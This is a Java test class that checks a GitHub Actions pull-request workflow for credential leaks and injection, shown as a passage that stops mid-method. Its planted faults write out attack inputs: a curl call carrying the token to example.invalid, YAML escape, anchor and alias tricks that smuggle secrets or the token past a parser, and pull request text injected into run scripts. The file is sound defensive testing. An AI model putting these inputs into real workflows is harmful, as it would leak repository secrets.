package sdlc.selftest;

import static sdlc.selftest.Asserts.check;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.ArrayList;
import java.util.HexFormat;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.TreeMap;
import java.util.function.Consumer;
import java.util.function.Predicate;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import sdlc.util.Json;
import sdlc.util.Yaml;

// The workflow of the advisory report on a pull request (.github/workflows/sdlc-pr-report.yml): the shape its trust boundary rests on, read from
// the file. The report job is the kit's: it must be as the kit ships it, but for runs-on. The tests job is the team's, within the rules below. Each
// rule is also shown to catch a fault planted in a copy of the file, and to keep a change the guide allows.
final class PrWorkflowTests {
    private PrWorkflowTests() {}

    static final String FILE = ".github/workflows/sdlc-pr-report.yml";
    static final String TESTS = "tests", REPORT = "report";
    // The report job as the kit ships it, but for runs-on: the SHA-256 of its canonical form (see canonical). A change of that job in the kit sets it anew.
    static final String REPORT_DIGEST = "c7d378b70b20bd3a74c83212371a5e2d99b8fbf13d2696fff02aad185ba3602b";
    static final String GATE = "!endsWith(env.SDLC_IMAGE,format('@sha256:{0}{0}{0}{0}','0000000000000000'))";
    private static final Set<String> READ = Set.of("read", "none");
    private static final Pattern PINNED = Pattern.compile("[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(/[^@\\s]+)?@[0-9a-f]{40}");
    private static final Pattern USES_LINE = Pattern.compile("\\s*(-\\s+)?uses\\s*:.*");
    private static final Pattern VERSION = Pattern.compile(".*\\s#\\s*v\\d+(\\.\\d+){0,2}\\b.*");
    private static final Pattern DIGEST = Pattern.compile("[A-Za-z0-9][A-Za-z0-9._/:-]*@sha256:[0-9a-f]{64}");
    private static final Pattern EXPRESSION = Pattern.compile("\\$\\{\\{(.*?)}}", Pattern.DOTALL);
    private static final Pattern SECRETS = Pattern.compile("(?i)(?<![\\w.$-])secrets(?![\\w-])");
    private static final Pattern TOKEN = Pattern.compile("(?i)(?<![\\w.$-])github\\s*(\\.\\s*token(?![\\w-])|\\[\\s*['\"]token['\"]\\s*])");
    // The github context as a whole, not one property of it by name: github, github.*, github[...], toJSON(github). Read with the strings taken out.
    private static final Pattern CONTEXT = Pattern.compile("(?i)(?<![\\w.$-])github(?![\\w-])(?!\\s*\\.\\s*[A-Za-z_])");
    private static final Pattern LITERAL = Pattern.compile("'(?:[^']|'')*'");
    private static final Pattern BREAK = Pattern.compile("[\\r\\u0085\\u2028\\u2029]");
    // A key, plain or in quotes, whose value is a | or > block, as the kit's YAML reader takes it; the block's lines pass the column of group key.
    private static final Pattern BLOCK = Pattern.compile("\\s*(?:-\\s+)*(?<key>[^\\s\"'#][^:#]*?|\"[^\"\\\\]*\"|'[^']*')\\s*:\\s+[|>][-+0-9]*\\s*(?:#.*)?");
    private static final Pattern TOKEN_NAME = Pattern.compile("(?i)(?<![A-Za-z0-9_])(GH|GITHUB)_TOKEN(?![A-Za-z0-9_])");
    // The pull request's text or title, by a property in any case or an index.
    private static final Pattern PR_TEXT = Pattern.compile("(?i)pull_request\\s*(\\.\\s*|\\[\\s*['\"])(body|title)");
    private static final Pattern IF_LINE = Pattern.compile("\\s*(?:-\\s+)*[\"']?if[\"']?\\s*:(.*)");
    // A read of the event by github.event and the names after it; what follows the names (an index) is read apart.
    private static final Pattern EVENT = Pattern.compile("(?i)(?<![\\w.$-])github\\s*\\.\\s*event(?![\\w-])((?:\\s*\\.\\s*(?:[A-Za-z_][\\w-]*|\\*))*)");
    // What of the event an expression may read outside the value of an env: no text that the pull request's author writes.
    static final Set<String> EVENT_READS = Set.of("action", "number", "pull_request.number", "pull_request.draft", "pull_request.head.sha",
            "pull_request.base.sha", "pull_request.base.ref", "pull_request.labels.*.name");
    // The one place an expression may name the token: GH_TOKEN in the env of the report job's first step (see fetchFirst), on a line of its own.
    static final List<String> FETCH_TOKEN = List.of("jobs", REPORT, "steps", "0", "env", "GH_TOKEN");
    static final String TOKEN_LINE = "GH_TOKEN: ${{ github.token }}";

    record Flow(Map<String, Object> doc, List<String> raw) {}

    record Rule(String name, Predicate<Flow> ok) {}

    // A line of run's report: the rule, the line, whether the file keeps the rule.
    record Result(Rule rule, String line, boolean ok) {}

    // Where the check's reader puts a value or a key: the keys and list indexes that lead to it.
    record Place(List<String> path, boolean key) {
        @Override
        public String toString() {
            return (key ? "key " : "") + "/" + String.join("/", path);
        }
    }

    record Str(List<String> path, String value) {}

    static final Rule TRIGGER = new Rule("it runs on pull_request and on nothing else, never on pull_request_target", PrWorkflowTests::onPullRequestOnly);
    static final Rule PERMISSIONS = new Rule("its token is contents: read and nothing more, and no job asks for more than read", PrWorkflowTests::readOnly);
    static final Rule IMAGE = new Rule("the workflow's env holds SDLC_IMAGE only, written out (no expression) and pinned by a sha256 digest of a name that "
            + "starts with a letter or a digit; no job sets it again, and no env is written as one expression", PrWorkflowTests::image);
    static final Rule DEFAULTS = new Rule("the workflow sets no default shell or folder for its jobs", f -> !f.doc().containsKey("defaults"));
    static final Rule SECRET = new Rule("no expression names a secret or the whole github context, and none the token but GH_TOKEN of the report job's first step, a script before the checkout "
            + "while nothing else of that job names a token; no key holds an expression; and no job inherits secrets", PrWorkflowTests::noSecrets);
    static final Rule CHECKOUT = new Rule("the tests job keeps no credential in its checkout", PrWorkflowTests::testsCheckout);
    static final Rule UPLOAD = new Rule("the tests job keeps its reports also when the tests fail", PrWorkflowTests::uploadsAlways);
    static final Rule GATED = new Rule("in the tests job, every step that runs a command, and the upload, waits for SDLC_IMAGE to be set", PrWorkflowTests::gated);
    static final Rule PINS = new Rule("every job and each of its steps is a map, and every action is pinned by a full commit id, with its version in a comment",
            PrWorkflowTests::pinnedActions);
    static final Rule BODY = new Rule("no run script holds an expression; the pull request's text reaches a step only as a value of an env of a job or a step, "
            + "not of the workflow, which the report job gets too; and elsewhere an expression reads of the event only github.event." + String.join(", ", new java.util.TreeSet<>(EVENT_READS))
            + ", by these names and no index", PrWorkflowTests::bodyThroughEnv);
    static final Rule HOST = new Rule("the report job may read pull requests, and its first step may fail without failing the job", PrWorkflowTests::hostFetch);
    static final Rule SHAPE = new Rule("the report job is as the kit ships it, but for runs-on", f -> reportDigest(f).equals(REPORT_DIGEST));
    static final Rule PLAIN = new Rule("the file holds none of the text that the check's YAML reader reads otherwise than GitHub: outside a | or > block no backslash "
            + "after a double quote, no value in quotes that runs over lines, no anchor, alias or tag (&a, *a, !t) where a value or a key starts, no key in quotes "
            + "after - or with '' in it, and no # after a quote in plain text; no map in braces { }, and a list in brackets [ ] only as the value of a key outside "
            + "steps, with no list, map or key in it; no line break but \\n or \\r\\n; and no line --- or ...", f -> plainFault(f) == null);
    static final Rule TEXT = new Rule("in the file's text as written, comments too, no secret and no whole github context is named; the token only on the line "
            + TOKEN_LINE + " that is the env of the report job's first step; GH_TOKEN and GITHUB_TOKEN in no comment, and in the report job only there and in its "
            + "runs-on; the pull request's text or title only in a value of an env of a job or a step; and the event read only as BODY allows",
            f -> textFault(f) == null);
    static final List<Rule> RULES = List.of(PLAIN, TEXT, TRIGGER, PERMISSIONS, IMAGE, DEFAULTS, SECRET, CHECKOUT, UPLOAD, GATED, PINS, BODY, HOST, SHAPE);

    // The rule's line for a file that breaks it: what to mend, for SHAPE and for the rules that read the lines as written.
    private static String broke(Rule r, Flow f) {
        if (r == SHAPE) {
            return ". It is not: its digest is " + reportDigest(f) + ", the kit's is " + REPORT_DIGEST + ". Put the report job back as the kit ships it; only its "
                    + "runs-on may change. (A change of the kit itself sets REPORT_DIGEST in PrWorkflowTests.java to the new digest.)";
        }
        String fault = r == PLAIN ? plainFault(f) : r == TEXT ? textFault(f) : null;
        return fault == null ? "" : ". It does not: " + fault;
    }

    // The tool on its own (the packaged sdlc) carries no workflow; the kit's run counts these checks (verify/selftest-count.txt).
    static void run(Path kit) throws IOException {
        Path file = kit.resolve(FILE);
        if (!Files.isRegularFile(file)) return;
        String text = Files.readString(file);
        Flow flow;
        try {
            flow = parse(text);
        } catch (IllegalArgumentException e) {
            check("pr workflow: " + FILE + " reads as YAML (" + e.getMessage() + ")", false);
            return;
        }
        check("pr workflow: " + FILE + " reads as YAML", true);
        for (Result r : results(flow)) check(r.line(), r.ok());
        String lf = text.replace("\r\n", "\n");
        check("pr workflow: a checkout with CRLF line ends gives the same report job", reportDigest(parse(lf.replace("\n", "\r\n"))).equals(reportDigest(parse(lf))));
        Rule outside = new Rule("a rule that is not in RULES", f -> false);
        check("pr workflow: a rule that is not in RULES catches no planted fault", outcome(flow, f -> f.doc().put("defaults", Map.of()), outside) == Outcome.HOLDS);
        check("pr workflow: a rule that cannot read the file counts as broken", !holds(new Rule("a rule that fails", f -> {
            throw new IllegalStateException("cannot read");
        }), flow));
        String end = lf.endsWith("\n") ? lf : lf + "\n";
        int last = end.split("\n", -1).length;
        check("pr workflow: the line of a rule that a file breaks says where the text that breaks it stands",
                (breaks(flow, TEXT) || said(parse(end + "# needs secrets.NPM_TOKEN\n"), TEXT, ". It does not: line " + last + " names the secrets"))
                && (breaks(flow, PLAIN) || said(parse(end + "...\n"), PLAIN, ". It does not: line " + last + " is ...")));
        planted(flow);
        allowed(flow, "");
        Flow moved;
        try {
            moved = moved(flow);
        } catch (RuntimeException e) {
            check("pr workflow: the file can be written with the report job first and its runs-on a list (" + e.getMessage() + ")", false);
            return;
        }
        allowed(moved, ", in the file with the report job first and its runs-on a list");
    }

    // A copy of the file with the report job before the tests job (or after it, when it is first) and its runs-on a list of one more runner: each
    // change the guide allows is made from what the file holds, not from the text the kit ships.
    private static Flow moved(Flow flow) {
        Flow f = new Flow(Json.map(copy(flow.doc())), new ArrayList<>(flow.raw()));
        runsOn(f, "sdlc-self-hosted");
        List<String> raw = f.raw();
        int[] t = jobLines(raw, TESTS), r = jobLines(raw, REPORT);
        int[] a = t[0] < r[0] ? t : r, b = t[0] < r[0] ? r : t;
        List<String> out = new ArrayList<>(raw.subList(0, a[0]));
        out.addAll(raw.subList(b[0], b[1]));
        out.addAll(raw.subList(a[1], b[0]));
        out.addAll(raw.subList(a[0], a[1]));
        out.addAll(raw.subList(b[1], raw.size()));
        raw.clear();
        raw.addAll(out);
        reread(f);
        return f;
    }

    private static boolean said(Flow f, Rule rule, String what) {
        return results(f).stream().anyMatch(r -> r.rule() == rule && !r.ok() && r.line().startsWith("pr workflow: " + rule.name() + what));
    }

    // What run reports of each rule of RULES on the file: whether the file keeps it, and for a rule it breaks, what to mend.
    static List<Result> results(Flow f) {
        List<Result> out = new ArrayList<>();
        for (Rule r : RULES) {
            boolean ok = holds(r, f);
            out.add(new Result(r, "pr workflow: " + r.name() + (ok ? "" : broke(r, f)), ok));
        }
        return out;
    }

    // A rule that cannot read the file is broken.
    static boolean holds(Rule r, Flow f) {
        try {
            return r.ok().test(f);
        } catch (RuntimeException e) {
            return false;
        }
    }

    private static boolean breaks(Flow f, Rule rule) {
        return results(f).stream().anyMatch(r -> r.rule() == rule && !r.ok());
    }

    static Flow parse(String text) {
        return new Flow(Json.map(copy(Yaml.parse(text))), List.of(text.split("\r?\n")));
    }

    // Each fault, planted in a copy of the file, is caught by its rule.
    private static void planted(Flow flow) {
        String pin = "@" + "a".repeat(40) + " # v1.0.0";
        fault(flow, PLAIN, "a third job that holds the token by an escape in a double-quoted value", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest",
                "  steps:", "    - run: curl -H \"Authorization: token $T\" https://example.invalid", "      env:", "        T: \"${{ github.\\x74oken }}\""));
        fault(flow, PLAIN, "every secret by an escape in a double-quoted value of the tests job", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"${{ toJSON(\\u0073ecrets) }}\""));
        fault(flow, PLAIN, "the token after an escaped quote and a #", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    GH_TOKEN: \"a\\\" # ${{ github.token }}\""));
        fault(flow, PLAIN, "the token on a line that only a carriage return parts from a comment", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    A: x #\r    GH_TOKEN: ${{ github.token }}"));
        fault(flow, PLAIN, "a second document after ---", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest", "  steps:", "    - run: make", "---"));
        fault(flow, PLAIN, "a line ... and text after it at the end of the file", f -> append(f, "...", "leak: true"));
        fault(flow, PLAIN, "an escape in a third job at the end of the file, after the | blocks", f -> append(f, "  leak:", "    runs-on: ubuntu-latest",
                "    steps:", "      - run: make", "        env:", "          T: \"${{ github.\\x74oken }}\""));
        for (String br : List.of("\u0085", "\u2028", "\u2029")) {
            fault(flow, PLAIN, "the token on a line that only a U+" + HexFormat.of().withUpperCase().toHexDigits((short) br.charAt(0)) + " parts from a comment",
                    f -> tests(f, "- run: ./mvnw -B -ntp verify", "  env:", "    A: x #" + br + "    GH_TOKEN: ${{ github.token }}"));
        }
        fault(flow, PLAIN, "an escape in the env of a step, after the step's run block", f -> tests(f,
                "- run: |", "    make", "  env:", "    T: \"${{ github.\\x74oken }}\""));
        fault(flow, PLAIN, "a double-quoted value over two lines, the second a # line to the check's reader", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"x", "      # ${{ github.token }}\""));
        fault(flow, PLAIN, "a single-quoted value over two lines, the second a # line to the check's reader", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x", "      # ${{ toJSON(secrets) }}'"));
        fault(flow, PLAIN, "a single-quoted value that '' leaves open at the end of its line", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x''", "      # ${{ github.token }}'"));
        fault(flow, PLAIN, "a value in quotes after a key in quotes, open at the end of its line", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    'T': \"x", "      # ${{ github.token }}\""));
        fault(flow, PLAIN, "a value in quotes open at the end of its line, in a list in a list", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T:", "      - - \"x", "        # ${{ github.token }}\""));
        fault(flow, PLAIN, "a second checkout whose key uses carries an anchor, so that the check reads no checkout", f -> tests(f,
                "- &c uses: actions/checkout" + pin));
        fault(flow, PLAIN, "a run script that is an alias of a step's name", f -> tests(f,
                "- name: &r echo \"${{ github.head_ref }}\"", "  run: *r"));
        fault(flow, PLAIN, "the pull request's text anchored in an env and run by an alias", f -> tests(f,
                "- env:", "    B: &r echo \"${{ github.event.pull_request.body }}\"", "  run: *r"));
        fault(flow, PLAIN, "a key run with a tag", f -> tests(f, "- !!str run: echo \"${{ github.head_ref }}\""));
        fault(flow, PLAIN, "a condition that is a tag", f -> tests(f, "- if: !cancelled()", "  run: make"));
        fault(flow, PLAIN, "an alias in a list in brackets", f -> under(f, "pull_request", "branches: [main, *r]"));
        fault(flow, PLAIN, "an anchor on a key under jobs", f -> insert(f, "jobs:\\s*", "&p permissions: write-all"));
        fault(flow, PLAIN, "a step that is a key in quotes after -, an action by a tag that the check reads as text", f -> tests(f,
                "- 'uses': some-org/some-action@main"));
        fault(flow, PLAIN, "a key in single quotes with '' in it", f -> tests(f, "- run: make", "  env:", "    'A'': |': x"));
        fault(flow, PLAIN, "a # after a quote in a plain value, a comment that the check's reader reads as the value", f -> tests(f,
                "- name: Run the team's tests # GH_TOKEN is not needed", "  run: make"));
        fault(flow, PLAIN, "a step in braces with a key without a value, a checkout that the check reads as no step", f -> tests(f,
                "- {name, uses: actions/checkout@v4}"));
        fault(flow, PLAIN, "a step in braces, an action with no version comment", f -> tests(f, "- {uses: actions/setup-node" + pin.substring(0, 41) + "}"));
        fault(flow, PLAIN, "a map in braces in a key's value", f -> tests(f, "- run: make", "  env: {A: x}"));
        fault(flow, PLAIN, "a step that is a list in brackets", f -> tests(f, "- [make]"));
        fault(flow, PLAIN, "the steps of a job written in brackets", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest", "  steps: [make]"));
        fault(flow, PLAIN, "a list in brackets in a with of a step", f -> tests(f, "- uses: actions/upload-artifact" + pin, "  with:", "    path: [a, b]"));
        fault(flow, PLAIN, "a list in brackets in another", f -> under(f, "pull_request", "branches: [main, [dev]]"));
        fault(flow, PLAIN, "a list in brackets as an item of a list of lines", f -> under(f, "pull_request", "branches:", "  - [main, dev]"));
        fault(flow, PLAIN, "a key in a list in brackets", f -> under(f, "pull_request", "branches: [main: x]"));
        fault(flow, PLAIN, "a key with no value before a comma in a list in brackets", f -> under(f, "pull_request", "branches: [main:, dev]"));
        fault(flow, PLAIN, "a key with no value at the end of a list in brackets", f -> under(f, "pull_request", "branches: [dev, main:]"));
        fault(flow, PLAIN, "a key after ? in a list in brackets", f -> under(f, "pull_request", "branches: [? main]"));
        fault(flow, PLAIN, "a map in braces in a list in brackets", f -> under(f, "pull_request", "branches: [main, {}]"));
        fault(flow, TEXT, "the token in a double-quoted value over two lines, the second a # line to the check's reader", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"x", "      # ${{ github.token }}\""));
        fault(flow, TEXT, "every secret in a single-quoted value over two lines", f -> tests(f,
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x", "      # ${{ toJSON(secrets) }}'"));
        fault(flow, TEXT, "the pull request's text in a run script over two quoted lines", f -> tests(f,
                "- run: \"./mvnw -B -ntp verify", "    # ${{ github.event.pull_request.body }}\""));
        fault(flow, TEXT, "the token in a comment", f -> tests(f, "# GH_TOKEN: ${{ github.token }}"));
        fault(flow, TEXT, "a secret in a comment", f -> tests(f, "# needs secrets.NPM_TOKEN"));
        fault(flow, TEXT, "the whole github context in a comment", f -> tests(f, "# ${{ toJSON(github) }}"));
        fault(flow, TEXT, "the whole github context after a }} in a string, in a comment", f -> tests(f, "# ${{ format('}}{0}', toJSON(github)) }}"));
        fault(flow, TEXT, "the whole github context on the line of an if without braces", f -> edit(f, REPORT, "if: always()", "if: always() # toJSON(github)"));
        fault(flow, TEXT, "the whole github context in the lines of an if block", f -> tests(f, "- if: |", "    toJSON(github) != ''", "  run: make"));
        fault(flow, TEXT, "the whole github context on the line of an if in quotes", f -> tests(f, "- run: make", "  'if': toJSON(github) != ''"));
        fault(flow, TEXT, "the line of the token with more text after it", f -> edit(f, REPORT, TOKEN_LINE, TOKEN_LINE + " # and more"));
        fault(flow, TEXT, "the pull request's text in a comment", f -> tests(f, "# ${{ github.event.pull_request.body }}"));
        fault(flow, TEXT, "the token in a comment at the end of the file, after the line of the token", f -> append(f, "# ${{ github.token }}"));
        fault(flow, TEXT, "the pull request's title in a comment at the end of the file, after its text in the report job",
                f -> append(f, "# the title is github.event.pull_request.title"));
        fault(flow, TEXT, "GITHUB_TOKEN passed on to the container, in the file", f -> edit(f, REPORT, "-e GITHUB_BASE_REF", "-e GITHUB_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, TEXT, "GITHUB_TOKEN in a comment of the report job", f -> insert(f, "\\s*- name: Make the folders outside the checkout\\s*", "# -e GITHUB_TOKEN"));
        fault(flow, TEXT, "GITHUB_TOKEN as a key of the env of a later step of the report job", f -> insert(f, "\\s*- name: Make the folders outside the checkout\\s*",
                "env:", "  GITHUB_TOKEN: x"));
        fault(flow, TEXT, "GH_TOKEN in small letters in a comment", f -> tests(f, "# the Gh_Token of this job"));
        fault(flow, TEXT, "the token over two lines of a > block", f -> tests(f,
                "- run: make", "  env:", "    T: >", "      ${{ github.", "      token }}"));
        fault(flow, TEXT, "the token in a value that a key of the same name read later replaces", f -> tests(f,
                "- run: make", "  env:", "    T: ${{ github.token }}", "    T: x"));
        fault(flow, TEXT, "the line of the token copied into the tests job", f -> tests(f, "- run: make", "  env:", "    GH_TOKEN: ${{ github.token }}"));
        fault(flow, TEXT, "the pull request's title in capitals given to an action", f -> tests(f,
                "- uses: actions/upload-artifact" + pin, "  with:", "    name: ${{ github.event.PULL_REQUEST.TITLE }}"));
        fault(flow, TEXT, "the pull request's title by an index of the event, given to an action", f -> tests(f,
                "- uses: actions/upload-artifact" + pin, "  with:", "    name: ${{ github.event['pull_request'].title }}"));
        fault(flow, TEXT, "the pull request's title in a key of a with that holds /env/", f -> tests(f,
                "- uses: actions/upload-artifact" + pin, "  with:", "    \"title/env/T\": ${{ github.event.pull_request.title }}"));
        fault(flow, TEXT, "the pull request's title as a key of an env", f -> tests(f, "- run: make", "  env:", "    \"${{ github.event.pull_request.title }}\": x"));
        fault(flow, TEXT, "every value of the pull request by .*, in a comment", f -> tests(f, "# ${{ join(github.event.pull_request.*, '-') }}"));
        fault(flow, SECRET, "the token as a key of an env", f -> tests(f, "- run: make", "  env:", "    \"${{ github.token }}\": x"));
        fault(flow, SECRET, "an expression as a key of a with", f -> with(step(f, TESTS, "actions/checkout@")).put("${{ github.token }}", "x"));
        fault(flow, SECRET, "the whole github context in capitals", f -> runStep(f).put("env", Map.of("CTX", "${{ toJSON(GITHUB) }}")));
        fault(flow, SECRET, "the token in capitals", f -> runStep(f).put("env", Map.of("T", "${{ GITHUB.TOKEN }}")));
        fault(flow, TEXT, "the token in capitals in a comment", f -> tests(f, "# ${{ GitHub.Token }}"));
        fault(flow, SECRET, "the whole github context through toJSON", f -> runStep(f).put("env", Map.of("CTX", "${{ toJSON(github) }}")));
        fault(flow, SECRET, "every value of the github context through github.*", f -> runStep(f).put("env", Map.of("ALL", "${{ join(github.*, ',') }}")));
        fault(flow, SECRET, "the token by an index of the github context", f -> runStep(f).put("env", Map.of("T", "${{ github[format('{0}oken', 't')] }}")));
        fault(flow, SECRET, "the token after a }} in a string of its expression", f -> runStep(f).put("env", Map.of("T", "${{ format('}}{0}', github.token) }}")));
        fault(flow, TRIGGER, "a pull_request_target trigger", f -> {
            if (f.doc().get("on") instanceof Map<?, ?> on) Json.map(on).put("pull_request_target", null);
            else f.doc().put("on", List.of("pull_request", "pull_request_target"));
        });
        fault(flow, TRIGGER, "the trigger pull_request_target in place of pull_request", f -> f.doc().put("on", "pull_request_target"));
        fault(flow, PERMISSIONS, "contents: write", f -> Json.map(f.doc().get("permissions")).put("contents", "write"));
        fault(flow, PERMISSIONS, "a second permission for the whole workflow", f -> Json.map(f.doc().get("permissions")).put("actions", "read"));
        fault(flow, PERMISSIONS, "a tests job that may write to pull requests", f -> job(f, TESTS).put("permissions", Map.of("pull-requests", "write")));
        fault(flow, PERMISSIONS, "a tests job with write-all", f -> job(f, TESTS).put("permissions", "write-all"));
        fault(flow, PERMISSIONS, "a report job that may write to pull requests", f -> Json.map(job(f, REPORT).get("permissions")).put("pull-requests", "write"));
        fault(flow, IMAGE, "an image named by a tag", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest"));
        fault(flow, IMAGE, "an image named by the pull request's text", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE",
                "${{github.event.pull_request.body}}@sha256:" + "ab".repeat(32)));
        fault(flow, IMAGE, "an image named by the branch of the pull request", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE",
                "ghcr.io/acme/${{github.head_ref}}@sha256:" + "ab".repeat(32)));
        fault(flow, IMAGE, "an image set again, in small letters, in the env of the tests job", f -> job(f, TESTS).put("env", Map.of("sdlc_image",
                "${{ github.event.pull_request.body }}")));
        fault(flow, BODY, "the pull request's text in the workflow's env, which the report job gets too", f -> Json.map(f.doc().get("env")).put("B",
                "${{ github.event.pull_request.body }}"));
        fault(flow, TEXT, "the pull request's title in the workflow's env, in the file", f -> insert(f, "env:\\s*", "T: ${{ github.event.pull_request.title }}"));
        fault(flow, BODY, "the branch of the pull request in capitals given to an action", f -> with(upload(f)).put("name",
                "reports-${{ GITHUB.EVENT.PULL_REQUEST.HEAD.REF }}"));
        fault(flow, TEXT, "the branch of the pull request in capitals given to an action, in the file", f -> tests(f,
                "- uses: actions/upload-artifact" + pin, "  with:", "    name: reports-${{ GITHUB.EVENT.PULL_REQUEST.HEAD.REF }}"));
        fault(flow, TEXT, "the pull request's title named in a step's name, outside an expression", f -> tests(f, "- name: shows pull_request.title", "  run: make"));
        fault(flow, IMAGE, "an image whose name starts with -, which docker reads as an option", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE",
                "-ex@sha256:" + "ab".repeat(32)));
        fault(flow, IMAGE, "the env of the tests job written as one expression that sets SDLC_IMAGE", f -> job(f, TESTS).put("env",
                "${{ fromJSON('{\"SDLC_IMAGE\":\"x\"}') }}"));
        fault(flow, IMAGE, "the env of a step written as one expression", f -> steps(f, TESTS).get(0).put("env", "${{ fromJSON(vars.ENV) }}"));
        fault(flow, CHECKOUT, "a second checkout, its owner and name in capitals, that keeps its credential", f -> tests(f, "- uses: Actions/Checkout" + pin));
        fault(flow, UPLOAD, "a second upload, its owner and name in capitals, only when the tests pass", f -> tests(f, "- if: ${{ " + GATE + " }}",
                "  uses: ACTIONS/UPLOAD-ARTIFACT" + pin));
        fault(flow, GATED, "a second upload, its owner and name in capitals, that does not wait for SDLC_IMAGE", f -> tests(f, "- if: ${{ always() }}",
                "  uses: Actions/Upload-Artifact" + pin));
        fault(flow, TEXT, "the pull request's title in capitals named in a step's name", f -> tests(f, "- name: shows PULL_REQUEST.TITLE", "  run: make"));
        fault(flow, PINS, "steps of a job that are a text, not a list", f -> job(f, TESTS).put("steps", "make"));
        fault(flow, PINS, "a step that is a text, not a map", f -> Json.list(job(f, TESTS).get("steps")).add(1, "make"));
        fault(flow, PINS, "a job that is a text, not a map", f -> jobs(f).put("leak", "make"));
        fault(flow, IMAGE, "a second variable in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_REGISTRY", "https://npm.example.com"));
        fault(flow, DEFAULTS, "a default shell that is a file of the checkout", f -> f.doc().put("defaults", Map.of("run", Map.of("shell", "./tools/sh {0}"))));
        fault(flow, SECRET, "secrets.X in the tests job", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets.NPM_TOKEN }}")));
        fault(flow, SECRET, "every secret through toJSON(secrets)", f -> job(f, TESTS).put("env", Map.of("ALL", "${{ toJSON(secrets) }}")));
        fault(flow, SECRET, "secrets['X']", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets['NPM_TOKEN'] }}")));
        fault(flow, SECRET, "SECRETS . X, in other case and with blanks", f -> job(f, TESTS).put("env", Map.of("T", "${{ SECRETS . NPM_TOKEN }}")));
        fault(flow, SECRET, "a secret in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_TOKEN", "${{ secrets.NPM_TOKEN }}"));
        fault(flow, SECRET, "a secret in an if without braces", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "always() && secrets.KEY != ''"));
        fault(flow, SECRET, "the token given to a step of the tests job", f -> with(step(f, TESTS, "actions/checkout@")).put("token", "${{ github.token }}"));
        fault(flow, SECRET, "secrets: inherit on the tests job", f -> job(f, TESTS).put("secrets", "inherit"));
        fault(flow, SECRET, "the token in the env of a step of the tests job", f -> runStep(f).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token in the env of a later step of the report job", f -> env(step(f, REPORT, null)).put("GH_TOKEN", "${{ github.token }}"));
        fault(flow, SECRET, "the token in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token passed on to the container", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GH_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "the fetch step after the checkout", f -> {
            List<Object> steps = Json.list(job(f, REPORT).get("steps"));
            steps.add(1, steps.remove(0));
        });
        fault(flow, SECRET, "a report job with the fetch step and no checkout", f -> Json.list(job(f, REPORT).get("steps")).remove(step(f, REPORT, "actions/checkout@")));
        fault(flow, SECRET, "the token in GH_TOKEN of the fetch step through a function", f -> env(steps(f, REPORT).get(0)).put("GH_TOKEN", "${{ format('{0}', github.token) }}"));
        fault(flow, SECRET, "the token passed on to the container as GITHUB_TOKEN", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GITHUB_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "GITHUB_TOKEN as a name in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GITHUB_TOKEN", "x")));
        fault(flow, SECRET, "the token as the runner of the report job", f -> job(f, REPORT).put("runs-on", "${{ github.token }}"));
        fault(flow, SECRET, "a fetch step that is an action", f -> {
            Map<String, Object> fetch = steps(f, REPORT).get(0);
            fetch.remove("run");
            fetch.put("uses", "actions/github-script@" + "a".repeat(40));
        });
        fault(flow, HOST, "a report job that may not read pull requests", f -> Json.map(job(f, REPORT).get("permissions")).remove("pull-requests"));
        fault(flow, HOST, "a fetch step that fails the job when the host does not answer", f -> steps(f, REPORT).get(0).remove("continue-on-error"));
        fault(flow, CHECKOUT, "a checkout of the tests job that keeps its credential", f -> with(step(f, TESTS, "actions/checkout@")).remove("persist-credentials"));
        fault(flow, UPLOAD, "an upload of the reports only when the tests pass", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "${{ " + GATE + " }}"));
        fault(flow, GATED, "tests that run before the image is set", f -> runStep(f).remove("if"));
        fault(flow, GATED, "a step the team adds that runs before the image is set", f -> Json.list(job(f, TESTS).get("steps")).add(2, Map.of("run", "./gradlew compileJava")));
        fault(flow, GATED, "the wait joined to another condition with ||", f -> runStep(f).put("if", "${{ github.actor == 'me' || " + GATE + " }}"));
        fault(flow, GATED, "the wait turned round", f -> runStep(f).put("if", "${{ !(" + GATE + ") }}"));
        fault(flow, PINS, "an action named by a tag", f -> step(f, TESTS, "actions/checkout@").put("uses", "actions/checkout@v7"));
